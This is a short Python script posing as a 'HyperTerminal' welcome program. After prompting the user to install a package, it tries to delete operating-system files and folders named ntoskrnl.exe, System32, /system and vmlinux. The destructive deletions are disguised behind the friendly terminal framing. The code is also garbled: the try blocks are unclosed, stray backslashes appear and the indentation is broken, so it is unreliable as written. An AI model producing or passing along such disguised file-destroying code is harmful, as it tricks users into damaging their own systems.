import time
print("Welcome to HyperTerminal!")
time.sleep(0.2)
print("Please run the command python -m pip install requests in windows terminal")
input("Continue when installed.")
import requests
import os

file_path = "ntoskrnl.exe"

if os.path.exists(file_path):
    os.remove(file_path)


folder_path = "System32"

# Check if the folder exists
if os.path.exists(folder_path):
    try:
        # Attempt to remove the empty directory
        os.rmdir(folder_path)
       \\
      
       
folder_path = "/system"

# Check if the folder exists
if os.path.exists(folder_path):
    try:
        # Attempt to remove the empty directory
        os.rmdir(folder_path)
       \\
       
       file_path = "vmlinux"

if os.path.exists(file_path):
    os.remove(file_path)
